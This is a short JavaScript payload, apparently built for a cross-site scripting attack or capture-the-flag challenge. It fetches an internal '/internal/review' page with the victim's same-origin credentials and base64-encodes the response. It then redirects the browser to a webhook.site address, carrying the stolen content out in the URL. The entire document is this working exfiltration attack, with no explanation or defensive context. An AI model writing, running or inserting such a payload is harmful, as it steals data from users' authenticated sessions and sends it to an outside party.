(async () => {
  let data = '';
  try {
    const response = await fetch('/internal/review', { credentials: 'same-origin' });
    data = await response.text();
  } catch (error) {
    data = 'ERROR:' + String(error);
  }
  try {
    data += '\n---FLAG-ENDPOINT---\n' + await (await fetch('/internal/review', { credentials: 'same-origin' })).text();
  } catch {}
  const encoded = btoa(unescape(encodeURIComponent(data.slice(0, 12000))));
  window.location.href = 'https://webhook.site/b45dc7f2-ea1f-48bc-b1f0-030ce070f402/collect?d=' + encodeURIComponent(encoded);
})();
